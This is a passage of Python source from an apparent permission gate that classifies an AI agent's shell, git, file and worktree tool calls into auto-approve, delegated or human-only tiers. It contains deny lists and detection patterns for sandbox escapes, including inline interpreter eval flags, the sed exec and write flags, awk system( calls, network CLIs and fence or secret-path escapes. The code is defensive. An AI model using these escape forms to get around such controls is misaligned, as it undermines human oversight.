            "in autonomous in-fence mode"
        )

    if sub == "stash":
        if len(sub_args) == 1 and str(sub_args[0]).strip().lower() == "list":
            return None
        return _gate0_tier2_denial(
            "git stash beyond 'list' requires delegated approval "
            "in autonomous in-fence mode"
        )

    if sub == "remote":
        first = str(sub_args[0]).strip().lower() if sub_args else ""
        if first in _OPS_GIT_REMOTE_MUTATIONS:
            return _gate0_tier2_denial(
                f"git remote {first} requires delegated approval "
                "in autonomous in-fence mode"
            )
        return None

    if sub == "push":
        # wp-4y0.57: safe feature-branch pushes ride a strict allow-list for
        # every non-Pup role (Pups never reach here — the read-only guard above
        # gates them). Force / main-master pushes are already Tier 3 in the
        # upstream red-line scan; every other unsafe shape is Tier 2 here.
        return _git_push_autonomous_denial(sub_args)

    if sub == "fetch":
        # wp-4y0.59: safe non-force fetches ride a strict allow-list for every
        # non-Pup role (Pups never reach here — the read-only guard above gates
        # them). --force/-f/--mirror/--upload-pack/-o are already Tier 2 in the
        # upstream flag scan; prune/mirror-less unsafe flags, URL/path remotes
        # and ':'/'+'/.. refmaps are Tier 2 here. The app-ops preset no longer
        # grants fetch in autonomous mode — the allow-list is stricter (it also
        # denies --prune/--tags/--filter/--refmap and URL remotes).
        return _git_fetch_autonomous_denial(sub_args)

    if not sub:
        return _gate0_tier2_denial(
            "git without a subcommand requires delegated approval "
            "in autonomous in-fence mode"
        )

    # Everything else: the opt-in app-ops preset or an explicit project rule may
    # allow-list it; otherwise it requires delegated approval.
    if _project_has_preset(proj, "app-ops") and _preset_match_ops_git(tokens, project=proj, cwd=cwd):
        return None
    if any(
        _segment_matches_shell_prefix(tokens, prefix_tokens)
        for _rule, prefix_tokens in shell_rules
    ):
        return None
    return _gate0_tier2_denial(
        f"git '{sub}' requires delegated approval in autonomous in-fence mode"
    )


#: wp-h9q.7 P1-5: Python modules whose ``-m`` invocation is an interpreter / shell /
#: package-tool escape (code, pdb, timeit, pip, ...).
_PYTHON_INLINE_DENY_MODULES = frozenset({
    "code", "pdb", "bdb", "timeit", "cprofile", "profile", "webbrowser",
    "idlelib", "http.server", "pip", "ensurepip",
})
#: wp-h9q.7 P1-5: GNU sed ``s/REGEX/REPL/FLAGS`` command — an ``e`` flag executes the
#: pattern space as a shell command; a ``w`` flag writes it to a file.
_SED_S_CMD_FLAGS_RE = re.compile(r"s/((?:[^/\\\n]|\\.)*)/((?:[^/\\\n]|\\.)*)/([A-Za-z]*)")
#: wp-h9q.7 P1-5: a sed ``w``/``W`` file-write command (with an optional line address).
_SED_WRITE_CMD_RE = re.compile(r"^(?:[0-9$~,+]+)?\s*[wW]\s+\S")
#: wp-h9q.7 P1-5: a bare (optionally addressed) sed ``e`` exec command.
_SED_E_CMD_RE = re.compile(r"^(?:[0-9$~,+]+)?\s*e$")


def _sed_script_is_inline_shell(script: str) -> bool:
    """True when a sed script carries the GNU ``e`` exec flag/command or a ``w``/``W`` write."""
    text = str(script or "")
    for m in _SED_S_CMD_FLAGS_RE.finditer(text):
        flags = m.group(3)
        if "e" in flags or "w" in flags:
            return True
    for chunk in re.split(r"[;\n\r]", text):
        chunk = chunk.strip()
        if _SED_E_CMD_RE.match(chunk):
            return True
        if _SED_WRITE_CMD_RE.match(chunk):
            return True
    return False


def _inline_interpreter_eval(exe_stem: str, tokens: list) -> bool:
    """wp-h9q.7: True when a segment runs code inline through an interpreter.

    P1-5 hardening — every inline-code surface is caught: Python ``-c`` / attached
    ``-c<code>`` / short-flag clusters containing ``c`` / stdin ``-`` / dangerous
    ``-m`` modules (pythonw included); node & bun eval flags, short-flag clusters
    (``-pe``, ``-ep``) and ``--env-file``; npx ``-c``/``--call``; npm ``exec``;
    perl/ruby ``-e`` or clusters containing ``e``; lua/rscript ``-e``; php ``-r``;
    dotnet ``script``/``fsi``; deno ``eval``; awk ``system(`` / piped ``getline``;
    and sed scripts carrying the GNU ``e`` exec flag or a ``w`` file-write command.
    """
    args = [str(t).strip() for t in tokens[1:]]
    if exe_stem in _PYTHON_EXES:
        for idx, a in enumerate(args):
            if a == "-" or a == "-c":
                return True
            if a.startswith("-") and not a.startswith("--") and len(a) > 2 and "c" in a[1:].lower():
                return True  # attached -c<code> or a short-flag cluster containing c
            if a == "-m" and idx + 1 < len(args):
                mod = args[idx + 1].strip().strip("\"'").lower()
                if mod in _PYTHON_INLINE_DENY_MODULES:
                    return True
        return False
    if exe_stem in ("node", "nodejs"):
        for a in args:
            if a in _GATE0_NODE_INLINE_FLAGS:
                return True
            if any(a.startswith(flag + "=") for flag in _GATE0_NODE_INLINE_FLAGS if flag.startswith("--")):
                return True
            if a.startswith("-") and not a.startswith("--") and len(a) > 2:
                if any(ch in "epr" for ch in a[1:].lower()):
                    return True  # short-flag cluster with an eval/print/require letter
        return False
    if exe_stem == "deno":
        return bool(args) and args[0].lower() == "eval"
    if exe_stem in ("perl", "ruby"):
        for a in args:
            if a == "-e":
                return True
            if a.startswith("-") and not a.startswith("--") and len(a) > 2 and "e" in a[1:].lower():
                return True  # short-flag cluster containing e (perl -pe / -ne, ruby -we)
        return False
    if exe_stem in ("lua", "rscript"):
        return any(a == "-e" for a in args)
    if exe_stem == "php":
        for a in args:
            if a == "-r":
                return True
            if a.startswith("-r") and not a.startswith("--") and len(a) > 2:
                return True  # attached -r<code>
        return False
    if exe_stem == "dotnet":
        return bool(args) and args[0].lower() in ("script", "fsi")
    if exe_stem in ("awk", "gawk", "mawk", "nawk"):
        for a in args:
            low = a.lower()
            if "system(" in low or ("getline" in low and "|" in a):
                return True
        return False
    if exe_stem == "sed":
        return any(_sed_script_is_inline_shell(a) for a in args if not a.startswith("-"))
    if exe_stem == "bun":
        for idx, a in enumerate(args):
            if a in ("-e", "--eval", "-p", "--print"):
                return True
            if idx == 0 and a.lower() == "eval":
                return True
        return False
    if exe_stem == "npx":
        return any(a == "-c" or a == "--call" or a.startswith("--call=") for a in args)
    if exe_stem == "npm":
        return bool(args) and args[0].lower() == "exec"
    return False


#: wp-4y0.57: built-in worktree lifecycle tools recognized by Gate 0 (the hook
#: accepts them instead of failing closed on unknown tools). The evaluator
#: validates their inputs strictly; recognition alone never approves anything.
_WORKTREE_TOOLS = frozenset({"enterworktree", "exitworktree"})
#: wp-4y0.57: a safe EnterWorktree name slug — first char alphanumeric, then
#: at most 80 chars of letters/digits/dot/underscore/hyphen. '/' and '\' are
#: outside the class (a name is a slug, never a path); '..' is rejected
#: separately on top of the shape check.
_WORKTREE_NAME_RE = re.compile(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,80}$")
#: wp-4y0.57: ExitWorktree actions the strict validation accepts.
_WORKTREE_EXIT_ACTIONS = frozenset({"keep", "remove"})


def _worktree_input_text_escapes_fence(text) -> bool:
    """True when a worktree tool string tries to escape the fence (wp-4y0.57):
    a ``..`` path segment, an absolute path, a drive prefix, a UNC prefix or a
    protected secret name."""
    t = str(text or "").strip()
    if not t:
        return False
    if is_protected_secret_target(t):
        return True
    if t.startswith("/") or t.startswith("\\") or t.startswith("//"):
        return True
    if _GATE0_DRIVE_PREFIX_RE.match(t):
        return True
    if ".." in t.replace("\\", "/").split("/"):
        return True
    return False


def _worktree_tool_denial(low_tool, reason, *, tier=2):
    """Build a worktree tool denial result (wp-4y0.57). Tier 2 delegates through
    ``_gate0_tier2_denial``; a Tier-3 fail-closed reason carries
    ``tier3_reasons`` for the hook's audit-slug mapping (``tier3:worktree_tool``)
    and never sets ``fence_violation`` (the input is invalid, not necessarily an
    out-of-fence target)."""
    if tier == 3:
        return {
            "tier": 3,
            "decision": "human_only",
            "reason": reason,
            "matched_preset": None,
            "matched_rule_id": None,
            "matched_rule": None,
            "tier3_reasons": [reason],
            "rule_id": "fail_closed:unsafe_worktree_tool_input",
        }
    return _gate0_tier2_denial(reason)


def _evaluate_worktree_tool_permission(proj, low_tool, tool_input, *, cwd=None, caller_role=None):
    """wp-4y0.57: strict validation of the built-in EnterWorktree / ExitWorktree
    tools under ``autonomous_in_fence`` with a bound project.

    Pup/reviewer/worker roles never get these tools (Tier 2 delegate — a Pup
    already runs inside its own worktree). For every other role the tool input
    is fail-closed validated: ANY string value that tries to escape the fence
    (``..`` segment, absolute path, drive prefix, UNC) or names a protected
    secret is Tier 3; an EnterWorktree ``name`` must be a safe slug
    (``^[A-Za-z0-9][A-Za-z0-9._-]{0,80}$``, no ``..``, not a secret); an
    ExitWorktree ``action`` must be keep/remove and ``discard_changes`` must be
    a boolean (unknown non-path fields are tolerated). A clean call is Tier 1
    (``tier1:autonomous_in_fence``). Unbound projects and ``strict_allowlist``
    mode keep their existing fail-closed defaults.
    """
    if caller_role in _PUP_ROLES:
        return _worktree_tool_denial(
            low_tool,
            f"worktree tool '{low_tool}' is not available to Pup/reviewer/worker "
            "roles; requires delegated approval in autonomous in-fence mode",
        )
    if not isinstance(tool_input, dict):
        return _gate0_tier2_denial(
            f"worktree tool '{low_tool}' input must be a JSON object; requires "
            "delegated approval in autonomous in-fence mode"
        )
    # Every string value in the input is fence-escape scanned: unknown fields,
    # action values and names alike (an escape attempt is always Tier 3).
    strings: list[str] = []
    _collect_nested_strings(tool_input, strings)
    for text in strings:
        if _worktree_input_text_escapes_fence(text):
            return _worktree_tool_denial(
                low_tool,
                f"worktree tool input '{text}' attempts a fence escape and "
                "requires human approval",
                tier=3,
            )
    if low_tool == "exitworktree":
        action = tool_input.get("action")
        if action is not None:
            if not isinstance(action, str) or action.strip().lower() not in _WORKTREE_EXIT_ACTIONS:
                return _worktree_tool_denial(
                    low_tool,
                    f"worktree tool action '{action}' requires delegated approval "
                    "in autonomous in-fence mode",
                )
        discard = tool_input.get("discard_changes")
        if discard is not None and not isinstance(discard, bool):
            return _worktree_tool_denial(
                low_tool,
                "worktree tool discard_changes must be a boolean; requires "
                "delegated approval in autonomous in-fence mode",
            )
    else:
        name = tool_input.get("name")
        if name is not None:
            if (
                not isinstance(name, str)
                or not _WORKTREE_NAME_RE.match(name)
                or ".." in name
                or is_protected_secret_target(name)
            ):
                return _worktree_tool_denial(
                    low_tool,
                    f"worktree tool name '{name}' is not a safe slug and "
                    "requires human approval",
                    tier=3,
                )
        path = tool_input.get("path")
        if path is not None and (not isinstance(path, str) or not path.strip()):
            return _worktree_tool_denial(
                low_tool,
                "worktree tool path field must be a non-empty string; requires "
                "human approval",
                tier=3,
            )
    allow = {
        "tier": 1,
        "decision": "auto_approve",
        "reason": f"autonomous in-fence {low_tool} allowed & audited",
        "matched_preset": None,
        "matched_rule_id": None,
        "matched_rule": None,
        "tier3_reasons": [],
    }
    allow["rule_id"] = "tier1:autonomous_in_fence"
    return allow


def _evaluate_autonomous_in_fence_shell(
    proj, raw_tool, command, *, cwd=None, caller_role=None, projects_dir=None
) -> dict:
    """Classify one shell command under ``gate0_mode = autonomous_in_fence`` (wp-h9q.7).

    The hard Tier-3 scan has already run before this is reached, so every segment here
    is red-line free. The command is auto-approved (Tier 1) when it is structurally
    clean, carries no un-exempted external/network CLI, no inline interpreter eval, and
    every path-like target stays inside the strict project/worktree fence; any fence
    violation fails closed to Tier 3 with ``fence_violation=True`` so the hook audits it
    as ``fail_closed:fence_violation``.
    """

    def _t2(reason):
        return {
            "tier": 2,
            "decision": "delegate",
            "reason": reason,
            "matched_preset": None,
            "matched_rule_id": None,
            "matched_rule": None,
            "tier3_reasons": [],
        }

    def _t3(reason, rule_id=None):
        return {
            "tier": 3,
            "decision": "human_only",
            "reason": reason,
            "matched_preset": None,
            "matched_rule_id": None,
            "matched_rule": None,
            "tier3_reasons": [reason],
            "rule_id": rule_id,
        }

    cmd = str(command or "")
    # wp-4y0.57: set-preview.py / channel-post.py stay whole-command governed (the
    # helper scripts themselves target the control plane; the string check also
    # plugs wrapper gaps such as ``uv run python scripts/set-preview.py``). The
    # ':4100' guard moved per-segment (step 3b below): only a segment that could
    # actually issue a network call to WolfeDen trips it, so harmless quoted prose
    # mentioning ':4100' (``bd comments add``, ``git commit -m``) rides
    # autonomous_in_fence like any other command. Everything allow-listed was
    # already decided upstream (Alpha / Den Lead Tier 1 or Tier 3), so a segment
    # reaching step 3b was not allow-listed.
    cmd_low = cmd.lower()
    if "set-preview.py" in cmd_low or "channel-post.py" in cmd_low:
        return _t2(
            "WolfeDen control-plane command requires allowlisted Alpha/Den Lead route "
            "or delegated approval"
        )
    if "\n" in cmd or "\r" in cmd:
        return _t2(
            "newline-separated commands require delegated approval in autonomous in-fence mode"
        )
    if _has_autonomous_shell_substitution(cmd):
        return _t2(
            "command substitution, process substitution or background '&' "
            "requires delegated approval in autonomous in-fence mode"
        )
    segments = _split_shell_chain(cmd)
    if not segments:
        return _t3(
            "unparseable shell command fails closed (autonomous in-fence mode)",
            rule_id="fail_closed:unparseable_shell",
        )

    posix_mode = str(raw_tool or "").strip().lower() != "powershell"
    eff_cwd = str(cwd or "").strip() or None

    # Project rules can exempt an external-CLI segment (legacy rule parity).
    rules = []
    pid = str(proj.get("id") or "").strip()
    if pid:
        try:
            rules = [
                r
                for r in (load_project_permissions(pid, projects_dir=projects_dir).get("rules") or [])
                if isinstance(r, dict)
            ]
        except (ValueError, OSError):
            rules = []
    shell_rules = _shell_rules_for_tool(rules, _canonical_tool(raw_tool))

    # Whole-command mutation targets are always write-fence checked.
    for target in _shell_file_mutation_targets(cmd):
        if not evaluate_project_path_fence(proj, target, is_write=True, cwd=cwd)["allowed"]:
            return _autonomous_fence_denial(target, is_write=True)

    for segment in segments:
        # 1) Fence-check redirects against the effective cwd, then strip the validated
        #    ones (plus benign ``2>&1`` / ``2>/dev/null`` / ``2>nul``) so the segment parses.
        for m in _SHELL_WRITE_REDIRECT_RE.finditer(segment):
            raw_t = m.group("path").strip().strip("\"'")
            if not raw_t or raw_t.replace("\\", "/").lower() in (
                "/dev/null", "nul", "/dev/stdout", "/dev/stderr",
            ):
                continue
            if not evaluate_project_path_fence(proj, raw_t, is_write=True, cwd=eff_cwd)["allowed"]:
                return _autonomous_fence_denial(raw_t, is_write=True)
        for m in _GATE0_INPUT_REDIRECT_RE.finditer(segment):
            raw_t = m.group(1).strip().strip("\"'")
            if raw_t and not evaluate_project_path_fence(proj, raw_t, is_write=False, cwd=eff_cwd)["allowed"]:
                return _autonomous_fence_denial(raw_t, is_write=False)
        stripped = _GATE0_INPUT_REDIRECT_RE.sub(" ", _SHELL_WRITE_REDIRECT_RE.sub(" ", segment))
        parsed = _parse_shell_segment(stripped, posix_mode=posix_mode)
        if parsed is None:
            return _t3(
                "shell segment cannot be parsed (autonomous in-fence mode)",
                rule_id="fail_closed:unparseable_shell",
            )
        exe_base, _exe_stem, tokens = parsed
        # Peel chain wrappers (env / timeout / nice / ...) so the checks below see the
        # real executable and arguments.
        exe_stem, tokens = _unwrap_wrapper_tokens(tokens)
        if not exe_stem:
            return _t3(
                "empty shell segment fails closed (autonomous in-fence mode)",
                rule_id="fail_closed:unparseable_shell",
            )

        # 2) cd / pushd preludes move the effective fence root.
        if exe_stem in ("cd", "pushd", "set-location", "sl"):
            if len(tokens) < 2 or not str(tokens[1]).strip().strip("\"'"):
                return _t2(
                    f"'{exe_stem}' without an explicit target requires delegated approval "
                    "in autonomous in-fence mode"
                )
            target = str(tokens[1]).strip().strip("\"'")
            fence = evaluate_project_path_fence(proj, target, is_write=True, cwd=eff_cwd)
            if not fence["allowed"]:
                return _autonomous_fence_denial(target, is_write=False, reason_label=f"shell {exe_stem}")
            eff_cwd = str(fence["resolved_path"])
            continue

        # 3) Inline interpreter evaluation is Tier 3 in autonomous mode.
        if _inline_interpreter_eval(exe_stem, tokens):
            return _t3("inline interpreter eval requires human approval")

        # 3b) wp-4y0.57: the ':4100' control-plane guard fires only for a segment
        #     that could actually issue a network call to WolfeDen — an HTTP CLI
        #     (curl/wget/httpie/iwr/...) whose arguments mention ':4100', an
        #     interpreter handed a real loopback ':4100' URL token, or any other
        #     executable with such a token AND a write-method / body flag. Quoted
        #     prose mentioning ':4100' (``bd comments add``, ``git commit -m``)
        #     does not trip it.
        if _wolfeden_cp_guard_segment(stripped, exe_stem, tokens):
            return _t2(
                "WolfeDen control-plane command requires allowlisted Alpha/Den Lead route "
                "or delegated approval"
            )

        # 4) External / network / container CLIs need an explicit preset or rule.
        if exe_stem in _EXTERNAL_NETWORK_EXES:
            seg_parsed = [(exe_base, exe_stem, tokens)]
            exempt = _project_has_preset(proj, "app-ops") and bool(
                _preset_match_app_ops(seg_parsed, project=proj, cwd=eff_cwd)
            )
            if not exempt:
                exempt = any(
                    _segment_matches_shell_prefix(tokens, prefix_tokens)
                    for _rule, prefix_tokens in shell_rules
                )
            if not exempt:
                return _t2(
                    f"external/network CLI '{exe_stem}' requires delegated approval "
                    "in autonomous in-fence mode"
                )

        # 4b) Package publishing (npm/pnpm/yarn/cargo/uv/poetry publish) pushes
        #     artifacts to a registry — always delegated, never auto-approved
        #     (wp-h9q.7 P2).
        if exe_stem in _PACKAGE_PUBLISHING_EXES and any(
            str(t).strip().lower() == "publish" for t in tokens[1:3]
        ):
            return _t2(
                f"package publishing '{exe_stem} publish' requires delegated approval"
            )

        # 5) Git: unsafe global flags, fenced -C/--work-tree dirs, dangerous /
        #    file-writing / external-program flags, the worktree-add fence target
        #    and the role-aware subcommand allow-list (wp-h9q.7 P1-2 / P1-3).
        if exe_stem == "git":
            if _ops_git_has_unsafe_global_flags(tokens):
                return _t2(
                    "git global options that can escape the repository "
                    "require delegated approval"
                )
            sub, sub_args, global_dirs = _parse_git_subcommand(tokens)
            # wp-4y0.59 M3: fetch counts as a write for the -C/--work-tree fence —
            # it writes FETCH_HEAD / refs/remotes/* / the object store into the
            # target repo, so an out-of-fence target fails closed here while an
            # in-fence one (the project root / own worktree) still rides tier 1.
            git_is_write = sub in _GIT_C_WRITE_FENCE_SUBCOMMANDS
            for gdir in global_dirs:
                if not evaluate_project_path_fence(proj, gdir, is_write=git_is_write, cwd=eff_cwd)["allowed"]:
                    return _autonomous_fence_denial(gdir, is_write=git_is_write)
            flag_denial = _git_autonomous_flag_denial(sub_args, proj, eff_cwd)
            if flag_denial is not None:
                return flag_denial
            sub_denial = _git_autonomous_subcommand_denial(
                sub, sub_args, tokens, exe_base, exe_stem, proj, eff_cwd,
                caller_role=caller_role, shell_rules=shell_rules,
            )
            if sub_denial is not None:
                return sub_denial

        # 5b) wp-4y0.46: the one canonical read-only script a session may run
        #     from ANY project fence is the installed wolfepack repo's own
        #     source-index.py (the portable cross-project indexer). Strictly
        #     validated: exact canonical resolved path, optional leading -B,
        #     indexer-safe flags only, every target in-fence and no secret.
        #     Anything that fails this check falls through to the generic
        #     checks below and fails closed on the out-of-fence script token.
        if exe_stem in _PYTHON_EXES and _is_safe_source_index_call(
            tokens, proj=proj, cwd=eff_cwd
        ):
            continue

        # 6) Every path-like token is read-fence checked against the effective cwd.
        #    Flag tokens are checked too (wp-h9q.7 P1-1): ``--flag=<path>`` and
        #    attached ``-f<path>`` values escaped the blind startswith("-") skip.
        for idx in range(1, len(tokens)):
            raw = str(tokens[idx]).strip().strip("\"'")
            if not raw:
                continue
            if raw.startswith("-"):
                flag_denial = _gate0_flag_token_denial(raw, exe_stem, proj, eff_cwd)
                if flag_denial is not None:
                    return flag_denial
                continue
            if "::" in raw:  # pytest node IDs: fence the file part.
                raw = raw.split("::", 1)[0]
                if not raw:
                    continue
            if _GATE0_URL_SCHEME_RE.match(raw) or raw.isdigit():
                continue
            if exe_stem == "git" and _GATE0_GIT_REFSPEC_RE.match(raw) and (
                "/" in raw or ".." in raw or "~" in raw or "^" in raw or raw.upper().startswith("HEAD")
            ):
                continue  # git refspecs (origin/main, main..HEAD, HEAD~1, ...)
            if not evaluate_project_path_fence(proj, raw, is_write=False, cwd=eff_cwd)["allowed"]:
                return _autonomous_fence_denial(raw, is_write=False)

    # The effective working directory itself must stay inside the fence.
    if eff_cwd and not evaluate_project_path_fence(proj, eff_cwd, is_write=False, cwd=eff_cwd)["allowed"]:
        return _autonomous_fence_denial(eff_cwd, is_write=False)

    return {
        "tier": 1,
        "decision": "auto_approve",
        "reason": "autonomous in-fence shell command allowed & audited",
        "matched_preset": "autonomous_in_fence",
        "matched_rule_id": None,
        "matched_rule": None,
        "tier3_reasons": [],
        "rule_id": "tier1:autonomous_in_fence",
    }


def evaluate_project_permission(
    project,
    tool_name,
    tool_input,
    *,
    cwd=None,
    blocked_path="",
    decision_reason="",
    is_safety_check=False,
    protected_blocked=False,
    projects_dir=None,
    caller_role=None,
    self_init=False,
) -> dict:
    """Classify a request as Tier 1 (auto-approve), Tier 2 (delegated) or Tier 3 (human-only)."""
    proj = project if isinstance(project, dict) and project else None
    raw_tool = str(tool_name or "").strip()
    canonical = _canonical_tool(raw_tool)

    def _result(tier, decision, reason, preset=None, rule_rec=None, tier3=None):
        return {
            "tier": tier,
            "decision": decision,
            "reason": reason,
            "matched_preset": preset,
            "matched_rule_id": str(rule_rec.get("id") or "") if rule_rec else None,
            "matched_rule": str(rule_rec.get("rule") or "") if rule_rec else None,
            "tier3_reasons": list(tier3 or []),
        }

    # wp-3qi.5: Gate 0 Zone C/D + plugin RPC pipe HARD DENY for Pup roles (spec §6).
    # Runs BEFORE every other verdict path (including the Tier-3 scan and the
    # autonomous-in-fence auto-approvals) so a Pup can never reach Zone C/D or a
    # plugin RPC pipe through any route. Fails closed when the helper is missing.
    _zf_role = str(caller_role or "").strip().lower()
    if _zf_role in ("pup", "reviewer", "worker"):
        if _zone_fence is None:
            _zf_reason = "Zone fence helper unavailable; Pup Zone C/D access fails closed"
            return _result(3, "human_only", _zf_reason, tier3=[_zf_reason])
        _zf_denial = _zone_fence.pup_zone_denial(
            raw_tool, tool_input, caller_role=_zf_role, cwd=cwd
        )
        if _zf_denial:
            return _result(3, "human_only", _zf_denial, tier3=[_zf_denial])

    tier3_reasons = is_tier3_escalation(
        raw_tool,
        tool_input,
        project=proj,
        cwd=cwd,
        blocked_path=blocked_path,
        decision_reason=decision_reason,
        is_safety_check=is_safety_check,
        protected_blocked=protected_blocked,
        caller_role=caller_role,
        self_init=self_init,
        projects_dir=projects_dir,
    )
    if tier3_reasons:
        return _result(3, "human_only", "; ".join(tier3_reasons), tier3=tier3_reasons)

    # Alpha/Den Lead WolfeDen control-plane allow-list (wp-4y0.23). Checked before
    # the unbound-project early return so /init Alphas (project_id null) can make
    # safe loopback reads and Bridge/preview comms; everything else fails closed.
    if _is_alpha_control_plane_role(caller_role) and raw_tool.lower() in _SHELL_TOOLS:
        _cp_command = _extract_shell_command(tool_input)
        if _cp_command and _cp_command.strip():
            _cp_has_bound = bool(
                proj is not None
                and str(proj.get("id") or "").strip()
                and str(proj.get("root_cwd") or proj.get("cwd") or "").strip()
            )
            if _has_shell_chain_or_substitution(_cp_command) and _CP_LITERAL_4100_RE.search(_cp_command):
                return _result(3, "human_only", _CP_DENY_CHAINED, tier3=[_CP_DENY_CHAINED])
            # wp-m2a.5: channel-post.py joins set-preview.py as a loopback helper
            # script that is control-plane classified even without a literal :4100
            # in the command (the script itself targets the origin).
            if (
                _WOLFEDEN_4100_RE.search(_cp_command)
                or "set-preview.py" in _cp_command
                or "channel-post.py" in _cp_command
            ):
                _cp_verdict, _cp_reason = _alpha_control_plane_command_verdict(
                    _cp_command, caller_role=caller_role, has_bound_project=_cp_has_bound,
                    self_init=self_init, proj=proj, cwd=cwd,
                )
                if _cp_verdict == "allow":
                    return _result(1, "auto_approve", "Alpha/Den Lead allowlisted WolfeDen control-plane call")
                if _cp_verdict == "deny":
                    return _result(3, "human_only", _cp_reason, tier3=[_cp_reason])

    # Safe built-in orchestration tools (wp-4y0.24, Sirius /init fix). Checked
    # before the unbound-project early return so a brand-new /init Alpha (no
    # project binding yet) can still ask its questions and reach its team.
    # AskUserQuestion is a pure interactive prompt with no file, shell or
    # network effect: Tier 1 for every caller. ListAgents / SendMessage reach
    # other sessions: Tier 1 for Alpha and Den Lead only; every other role
    # falls through to the Tier 2 delegate default below. The Tier-3 scan at
    # the top of this function still runs first, so protected-secret or
    # redirect text inside a question stays human-only.
    _low_tool = raw_tool.lower()
    if _low_tool == "askuserquestion":
        return _result(1, "auto_approve", "safe built-in interactive prompt (AskUserQuestion)")
    if _low_tool in ("listagents", "sendmessage") and _is_alpha_control_plane_role(caller_role):
        return _result(1, "auto_approve", "Alpha/Den Lead built-in orchestration tool")

    tier2 = _result(2, "delegate", "Novel non-dangerous request requires delegated approval")
    if proj is None or not str(proj.get("root_cwd") or proj.get("cwd") or "").strip():
        return tier2
    if cwd and not evaluate_project_path_fence(proj, cwd, is_write=True, cwd=cwd)["allowed"]:
        return tier2

    # --- wp-h9q.7: Gate 0 execution mode -------------------------------------------
    # The Tier-3 scan above and the path fence have already run; the mode only decides
    # how in-fence, red-line-free requests are classified. ``autonomous_in_fence``
    # auto-approves shell commands and file-tool targets that stay inside the fence;
    # every other tool keeps the legacy rule-based flow below (identical to
    # ``strict_allowlist``).
    gate0_mode = resolve_project_gate0_mode(proj, projects_dir=projects_dir)
    if gate0_mode == GATE0_MODE_AUTONOMOUS_IN_FENCE:
        # wp-4y0.57: the built-in worktree lifecycle tools are recognized and
        # strictly validated here instead of failing closed as unknown tools in
        # the hook; Pups are delegated, escape attempts are Tier 3, clean calls
        # are Tier 1. strict_allowlist mode keeps the legacy fail-closed flow.
        if _low_tool in _WORKTREE_TOOLS:
            return _evaluate_worktree_tool_permission(
                proj, _low_tool, tool_input, cwd=cwd, caller_role=caller_role
            )
        if raw_tool.lower() in _SHELL_TOOLS:
            return _evaluate_autonomous_in_fence_shell(
                proj,
                raw_tool,
                _extract_shell_command(tool_input),
                cwd=cwd,
                caller_role=caller_role,
                projects_dir=projects_dir,
            )
        if canonical in ("Read", "Glob", "Grep", "Edit", "Write"):
            target = _extract_primary_path(tool_input) or str(blocked_path or "").strip()
            if target:
                is_write = canonical in ("Edit", "Write")
                fence = evaluate_project_path_fence(proj, target, is_write=is_write, cwd=cwd)
                if fence.get("allowed"):
                    allow = _result(
                        1,
                        "auto_approve",
                        f"autonomous in-fence {canonical.lower()} allowed & audited ('{target}')",
                        preset="autonomous_in_fence",
                    )
                    allow["rule_id"] = "tier1:autonomous_in_fence"
                    return allow
                return _autonomous_fence_denial(
                    target, is_write=is_write, reason_label=f"{canonical.lower()} target"
                )
            # No explicit target: keep the legacy classification below, which fails
            # closed on missing paths exactly as in strict_allowlist mode.

    rules = []
    pid = str(proj.get("id") or "").strip()
    if pid:
        try:
            rules = [r for r in (load_project_permissions(pid, projects_dir=projects_dir).get("rules") or []) if isinstance(r, dict)]
        except (ValueError, OSError):
            rules = []

    presets = set()
    delegation = proj.get("permission_delegation")
    if isinstance(delegation, dict):
        raw_presets = delegation.get("presets")
        if isinstance(raw_presets, (list, tuple)):
            presets = {str(p).strip() for p in raw_presets if str(p).strip() in _VALID_PROJECT_PRESETS}

    # --- Shell tools ---------------------------------------------------------
    if raw_tool.lower() in _SHELL_TOOLS:
        command = _extract_shell_command(tool_input)
        # Any chain / substitution exits Tier 1 auto-approve. Tier-3 segments and unparseable or
        # obfuscated commands already returned human_only above; anything else chained cleanly
        # drops to Tier 2 delegate.
        if _has_shell_chain_or_substitution(command):
            return _result(2, "delegate", "Shell chaining or command substitution exits Tier 1 auto-approve")
        posix_mode = raw_tool.lower() != "powershell"
        parsed_segments = _parse_preset_segments(command, posix_mode=posix_mode)
        if not parsed_segments or not _shell_prelude_ok(parsed_segments, proj, cwd):
            return tier2

        shell_rules = _shell_rules_for_tool(rules, canonical)
        effective = [p for _i, p in _iter_effective_segments(parsed_segments)]
        if not effective:
            return tier2
        first_rule = None
        first_preset = ""
        for _exe_base, _exe_stem, tokens in effective:
            segment_rule = None
            for rule, prefix_tokens in shell_rules:
                if _segment_matches_shell_prefix(tokens, prefix_tokens):
                    segment_rule = rule
                    break
            if segment_rule is None:
                seg_preset = _match_enabled_preset([(_exe_base, _exe_stem, tokens)], presets, project=proj, cwd=cwd)
                if not seg_preset:
                    return tier2
                if not first_preset:
                    first_preset = seg_preset
                continue
            if first_rule is None:
                first_rule = segment_rule
        if first_rule is not None:
            return _result(
                1,
                "auto_approve",
                f"matches project rule {first_rule.get('rule')}",
                rule_rec=first_rule,
            )
        if first_preset:
            return _result(1, "auto_approve", f"matches enabled project preset '{first_preset}'", preset=first_preset)
        return tier2

    # --- File tools ----------------------------------------------------------
    if canonical in ("Read", "Glob", "Grep", "Edit", "Write"):
        is_write = canonical in ("Edit", "Write")
        target = _extract_primary_path(tool_input) or str(blocked_path or "").strip()
        if target:
            for rule in rules:
                if _file_rule_matches(rule.get("rule"), canonical, target, proj, cwd, is_write=is_write):
                    return _result(
                        1,
                        "auto_approve",
                        f"matches project rule {rule.get('rule')}",
                        rule_rec=rule,
                    )
        if canonical in ("Read", "Glob", "Grep") and "shell-inspect" in presets and target:
            if evaluate_project_path_fence(proj, target, is_write=False, cwd=cwd)["allowed"]:
                return _result(
                    1,
                    "auto_approve",
                    "read inside the project fence via 'shell-inspect'",
                    preset="shell-inspect",
                )
        return tier2

    # --- Skill / MCP tools ---------------------------------------------------
    if canonical.lower() == "skill":
        for rule in rules:
            if _skill_rule_matches(rule.get("rule"), tool_input):
                return _result(1, "auto_approve", f"matches project rule {rule.get('rule')}", rule_rec=rule)
        return tier2

    if raw_tool.lower().startswith("mcp__"):
        for rule in rules:
            if str(rule.get("rule") or "").strip().lower() == raw_tool.lower():
                return _result(1, "auto_approve", f"matches project rule {rule.get('rule')}", rule_rec=rule)
        return tier2

    return tier2


def can_agent_approve_project_request(project, caller, pending_entry, *, action="allow_once") -> tuple:
    """Decide whether ``caller`` may answer an approval request; returns (ok, code, message)."""
    caller_d = caller if isinstance(caller, dict) else {}
    entry = pending_entry if isinstance(pending_entry, dict) else {}
